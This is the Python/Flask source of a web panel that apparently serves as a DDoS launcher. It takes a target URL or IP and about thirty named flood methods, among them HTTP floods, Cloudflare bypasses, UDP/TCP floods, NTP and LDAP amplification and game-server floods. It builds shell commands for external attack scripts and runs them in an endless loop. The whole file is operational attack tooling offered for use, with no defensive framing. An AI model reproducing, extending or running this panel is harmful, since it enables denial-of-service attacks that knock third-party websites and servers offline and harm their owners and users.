##############################
# DCFBD C2 Web Panel v2.3    #
# Infinite Attack & Fixes    #
##############################

import os, sys, time, webbrowser, subprocess, threading, signal
from queue import Queue
from flask import Flask, render_template_string, request, jsonify, Response

app = Flask(__name__)

# ---------- STATE ----------
attack_running = False
current_process = None

# ---------- LOG SYSTEM ----------
log_queue = Queue()

def log(msg, level="info"):
    ts = time.strftime("%H:%M:%S")
    color = {
        "info": "#e0e0e0",   
        "success": "#ffcc00", 
        "error": "#ff3333",   
        "warn": "#ff8800",    
    }.get(level, "#e0e0e0")
    
    entry = f'<div style="margin-bottom: 4px;"><span style="color:{color}">[{ts}]</span> {msg}</div>'
    log_queue.put(entry)
    print(f"[{ts}] {msg}")

def log_stream():
    while True:
        try:
            msg = log_queue.get(timeout=30)
        except:
            yield "data: \n\n"   
            continue
        yield f"data: {msg}\n\n"

# ---------- COMMAND BUILDER ----------
def build_command(method, args):
    m = method.lower()
    target = args.get("target", "").strip()
    type_arg = args.get("type", "GET").strip()
    
    # Basic sanitize
    target = target.replace(";", "").replace("|", "").replace("&", "")
    type_arg = type_arg.replace(";", "").replace("|", "").replace("&", "")

    t = "60"
    threads = "500"
    
    # LAYER 7
    if m == "crash":       return [f"go run Hulk.go -site {target} -data {type_arg}"]
    if m == "httpflood":   return [f"go run httpflood.go {target} {threads} {type_arg.lower()} {t} nil"]
    if m == "http-raw":    return [f"node HTTP-RAW {target} {t}"]
    if m == "http-socket": return [f"node HTTP-SOCKET {target} {threads} {t}"]
    if m == "http-rand":   return [f"node HTTP-RAND.js {target} {t}"]
    if m == "overflow":    return [f"./OVERFLOW {target} {type_arg} {threads}"]
    if m == "cf-bypass":   return [f"node cf.js {target} {t} {threads}"]
    if m == "cf-socket":   return ["python3 bypass.py"]
    if m == "cf-pro":      return ["python3 cf-pro.py"]
    if m == "uambypass":   return [f"node uambypass.js {target} {t} {threads} http.txt"]
    if m == "hyper":       return [f"node hyper.js {target} {t}"]
    if m == "slow":        return [f"node slow.js {target} {t}"]
    if m == "https-spoof": return [f"python3 https-spoof.py {target} {t} {threads}"]
    if m == "ovh-beam":    return [f"./OVH-BEAM {type_arg} {target} {t} 1024"]
    if m == "ovh-raw":     return [f"./ovh-raw {type_arg} {target} {t} {threads}"]

    # LAYER 4
    if m == "udp":        return [f"python2 udp.py {target} {type_arg} 0 0"]
    if m == "udpbypass":  return [f"./UDPBYPASS {target} {type_arg}"]
    if m == "std":        return [f"./STD-NOSPOOF {target} {type_arg}"]
    if m == "stdv2":      return [f"./std {target} {type_arg}"]
    if m == "flux":       return [f"./flux {target} {type_arg} {threads} 0"]
    if m == "slowloris":  return [f"./slowloris {target} {type_arg}"]
    if m == "tcp":        return [f"./100UP-TCP {type_arg} {target} {threads} {t}"] 
    if m == "nfo-killer": return [f"./nfo-killer {target} {type_arg} {threads} -1 {t}"]
    if m == "god":        return [f"perl god.pl {target} {type_arg} 65500 {t}"]
    if m == "destroy":    return [f"perl destroy.pl {target} {type_arg} 65500 {t}"]
    if m == "home":       return [f"perl home.pl {target} {type_arg} 65500 {t}"]

    # AMP / GAMES
    if m == "samp":       return [f"python2 samp.py {target} {type_arg}"]
    if m == "ldap":       return [f"./ldap {target} {type_arg} {threads} -1 {t}"]
    if m == "minecraft":  return [f"./MINECRAFT-SLAM {target} {type_arg} {threads} {t}"]
    if m == "ovh-amp":    return [f"./OVH-AMP {target} {type_arg}"]
    if m == "ntp":        return [f"./ntp {target} {type_arg} ntp.txt {threads} {t}"]

    return None

# ---------- RUNNER (LOOP) ----------
def run_attack(method, args, cmd):
    global attack_running, current_process
    log(f"Started INFINITE attack on {args.get('target')}", "warn")
    
    while attack_running:
        for single in cmd:
            if not attack_running:
                break
                
            log(f"Executing: {single}", "info")
            try:
                # Start process as new group to kill all children later
                current_process = subprocess.Popen(single, shell=True,
                                        stdout=subprocess.PIPE,
                                        stderr=subprocess.STDOUT,
                                        text=True, bufsize=1,
                                        preexec_fn=os.setsid if os.name != 'nt' else None)
                count = 0
                for line in current_process.stdout:
                    if not attack_running:
                        break
                    if line.strip():
                        log(f"  {line.strip()}", "info")
                    count += 1
                    if count > 50: # Prevent browser crash from too many logs
                        break
                
                # Wait for process to finish
                current_process.wait()
                
            except Exception as e:
                log(f"Error: {e}", "error")
                time.sleep(2)

        if attack_running:
            log("Attack cycle finished. Restarting in 2 seconds...", "warn")
            time.sleep(2) # Wait 2s before starting again

# ---------- WEB UI ----------
HTML = r"""
<!DOCTYPE html>
<html>
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>DCFBD C2 Panel</title>
<style>
  * { box-sizing: border-box; margin: 0; padding: 0; font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif; }
  
  body {
    background-color: #050505;
    color: #d4d4d4;
    min-height: 100vh;
    display: flex;
    flex-direction: column;
    padding: 15px;
  }

  header {
    text-align: center;
    margin-bottom: 20px;
    padding: 15px;
    background: rgba(20, 20, 20, 0.4);
    backdrop-filter: blur(10px);
    -webkit-backdrop-filter: blur(10px);
    border: 1px solid rgba(255, 255, 255, 0.05);
    border-radius: 12px;
    box-shadow: 0 4px 30px rgba(0, 0, 0, 0.5);
  }

  header h1 {
    font-size: 20px;
    color: #ffcc00;
    letter-spacing: 2px;
    text-shadow: 0 0 10px rgba(255, 204, 0, 0.3);
  }

  .main-container {
    display: flex;
    flex-direction: column;
    gap: 15px;
    max-width: 600px;
    margin: 0 auto;
    width: 100%;
  }

  .glass-panel {
    background: rgba(25, 25, 25, 0.5);
    backdrop-filter: blur(12px);
    -webkit-backdrop-filter: blur(12px);
    border: 1px solid rgba(255, 255, 255, 0.08);
    border-radius: 12px;
    padding: 20px;
    box-shadow: 0 4px 30px rgba(0, 0, 0, 0.6);
  }

  h2 {
    font-size: 12px;
    color: #ff3333;
    letter-spacing: 2px;
    margin-bottom: 15px;
    text-transform: uppercase;
    border-bottom: 1px solid rgba(255, 51, 51, 0.2);
    padding-bottom: 5px;
  }

  label {
    display: block;
    font-size: 12px;
    color: #aaaaaa;
    margin-bottom: 6px;
  }

  input, select {
    width: 100%;
    background: rgba(0, 0, 0, 0.4);
    border: 1px solid rgba(255, 255, 255, 0.1);
    color: #ffffff;
    padding: 12px;
    font-size: 14px;
    border-radius: 8px;
    outline: none;
    transition: all 0.3s ease;
    margin-bottom: 15px;
    appearance: none;
  }

  select {
    background-image: url("data:image/svg+xml;charset=US-ASCII,%3Csvg%20xmlns%3D%22http%3A%2F%2Fwww.w3.org%2F2000%2Fsvg%22%20width%3D%22292.4%22%20height%3D%22292.4%22%3E%3Cpath%20fill%3D%22%23ff3333%22%20d%3D%22M287%2069.4a17.6%2017.6%200%200%200-13-5.4H18.4c-5%200-9.3%201.8-12.9%205.4A17.6%2017.6%200%200%200%200%2082.2c0%205%201.8%209.3%205.4%2012.9l128%20127.9c3.6%203.6%207.8%205.4%2012.8%205.4s9.2-1.8%2012.8-5.4L287%2095c3.5-3.5%205.4-7.8%205.4-12.8%200-5-1.9-9.2-5.5-12.8z%22%2F%3E%3C%2Fsvg%3E");
    background-repeat: no-repeat;
    background-position: right 15px top 50%;
    background-size: 10px auto;
  }

  input:focus, select:focus {
    border-color: #ff3333;
    box-shadow: 0 0 10px rgba(255, 51, 51, 0.3);
  }

  .btn-group {
    display: flex;
    gap: 10px;
  }

  button {
    flex: 1;
    padding: 15px;
    color: #ffffff;
    border: 1px solid rgba(255, 255, 255, 0.1);
    font-weight: bold;
    font-size: 15px;
    letter-spacing: 1px;
    border-radius: 8px;
    cursor: pointer;
    transition: all 0.2s ease;
    text-transform: uppercase;
  }

  #btn-start {
    background: linear-gradient(135deg, #990000, #ff3333);
    box-shadow: 0 4px 15px rgba(255, 51, 51, 0.3);
  }

  #btn-start:hover { background: linear-gradient(135deg, #ff3333, #ff5555); }

  #btn-stop {
    background: linear-gradient(135deg, #333333, #555555);
    box-shadow: 0 4px 15px rgba(0, 0, 0, 0.5);
    display: none;
  }
  
  #btn-stop:hover { background: linear-gradient(135deg, #555555, #777777); }

  button:disabled {
    opacity: 0.5;
    cursor: not-allowed;
    box-shadow: none;
  }

  .logs {
    height: 250px;
    overflow-y: auto;
    background: rgba(0, 0, 0, 0.6);
    border-radius: 8px;
    padding: 12px;
    font-family: 'Courier New', Courier, monospace;
    font-size: 12px;
    line-height: 1.5;
    border: 1px solid rgba(255, 51, 51, 0.15);
  }

  .logs::-webkit-scrollbar { width: 6px; }
  .logs::-webkit-scrollbar-thumb { background: rgba(255, 51, 51, 0.4); border-radius: 3px; }

</style>
</head>
<body>

<header>
  <h1>DCFBD PANEL</h1>
</header>

<div class="main-container">
  
  <div class="glass-panel">
    <h2>Attack Console</h2>

    <label>Method</label>
    <select id="method">
      <option value="crash">crash</option>
      <option value="httpflood">httpflood</option>
      <option value="http-raw">http-raw</option>
      <option value="http-socket">http-socket</option>
      <option value="http-rand">http-rand</option>
      <option value="overflow">overflow</option>
      <option value="cf-bypass">cf-bypass</option>
      <option value="cf-socket">cf-socket</option>
      <option value="cf-pro">cf-pro</option>
      <option value="uambypass">uambypass</option>
      <option value="hyper">hyper</option>
      <option value="slow">slow</option>
      <option value="https-spoof">https-spoof</option>
      <option value="ovh-beam">ovh-beam</option>
      <option value="ovh-raw">ovh-raw</option>
      <option value="udp">udp</option>
      <option value="udpbypass">udpbypass</option>
      <option value="std">std</option>
      <option value="stdv2">stdv2</option>
      <option value="flux">flux</option>
      <option value="slowloris">slowloris</option>
      <option value="tcp">tcp</option>
      <option value="nfo-killer">nfo-killer</option>
      <option value="god">god</option>
      <option value="destroy">destroy</option>
      <option value="home">home</option>
      <option value="samp">samp</option>
      <option value="ldap">ldap</option>
      <option value="minecraft">minecraft</option>
      <option value="ovh-amp">ovh-amp</option>
      <option value="ntp">ntp</option>
    </select>

    <label>Target (URL / IP)</label>
    <input id="target" placeholder="http://target.com or 1.1.1.1" />

    <label>Type (Method / Port)</label>
    <input id="type" placeholder="GET / POST / 80 / 443" value="GET" />

    <div class="btn-group">
      <button id="btn-start" onclick="startAttack()">START ATTACK</button>
      <button id="btn-stop" onclick="stopAttack()">STOP ATTACK</button>
    </div>
  </div>

  <div class="glass-panel">
    <h2>Live Logs</h2>
    <div class="logs" id="logs"></div>
  </div>

</div>

<script>
const logBox = document.getElementById('logs');
const btnStart = document.getElementById('btn-start');
const btnStop = document.getElementById('btn-stop');

const es = new EventSource('/stream');
es.onmessage = (e) => {
  if (!e.data) return;
  logBox.innerHTML += e.data;
  logBox.scrollTop = logBox.scrollHeight;
};

function startAttack() {
  const payload = {
    method: document.getElementById('method').value,
    target: document.getElementById('target').value,
    type:   document.getElementById('type').value
  };

  if(!payload.target) {
    alert("Please enter a target URL or IP!");
    return;
  }

  btnStart.disabled = true;
  btnStart.textContent = 'RUNNING...';
  btnStop.style.display = 'block';
  
  fetch('/attack', {
    method: 'POST',
    headers: {'Content-Type': 'application/json'},
    body: JSON.stringify(payload)
  })
  .then(r => r.json())
  .then(d => {
    if (!d.ok) alert('Error: ' + d.error);
  });
}

function stopAttack() {
  fetch('/stop', { method: 'POST' })
  .then(r => r.json())
  .then(d => {
    btnStart.disabled = false;
    btnStart.textContent = 'START ATTACK';
    btnStop.style.display = 'none';
  });
}
</script>
</body>
</html>
"""

# ---------- ROUTES ----------
@app.route("/")
def index():
    return render_template_string(HTML)

@app.route("/stream")
def stream():
    return Response(log_stream(), mimetype="text/event-stream",
                    headers={"Cache-Control": "no-cache", "X-Accel-Buffering": "no"})

@app.route("/attack", methods=["POST"])
def attack():
    global attack_running
    data = request.get_json() or {}
    method = data.get("method", "").lower()
    
    if not method:
        return jsonify(ok=False, error="No method selected")
        
    if attack_running:
         return jsonify(ok=False, error="Attack is already running!")

    cmd = build_command(method, data)
    if not cmd:
        return jsonify(ok=False, error=f"Unknown method: {method}")

    attack_running = True
    threading.Thread(target=run_attack, args=(method, data, cmd), daemon=True).start()
    return jsonify(ok=True, cmd=cmd)

@app.route("/stop", methods=["POST"])
def stop():
    global attack_running, current_process
    attack_running = False
    log("Stopping attack...", "warn")
    
    if current_process:
        try:
            # Kill process group to ensure Go/Node/Python scripts die
            if os.name == 'nt':
                subprocess.call(['taskkill', '/F', '/T', '/PID', str(current_process.pid)])
            else:
                os.killpg(os.getpgid(current_process.pid), signal.SIGTERM)
        except Exception as e:
            log(f"Error killing process: {e}", "error")
            
    current_process = None
    log("Attack stopped.", "error")
    return jsonify(ok=True)

# ---------- MAIN ----------
def main():
    print("""
    =========================================
       DCFBD C2 WEB PANEL (Infinite Mode)
    =========================================
    """)
    print("  [*] Starting local server...")
    time.sleep(0.4)
    url = "http://127.0.0.1:5000"
    print("  [+] Panel ready -> " + url)
    print("  [*] Opening in browser...\n")
    threading.Timer(1.2, lambda: webbrowser.open(url)).start()
    
    app.run(host="127.0.0.1", port=5000, debug=False, threaded=True, use_reloader=False)

if __name__ == "__main__":
    main()
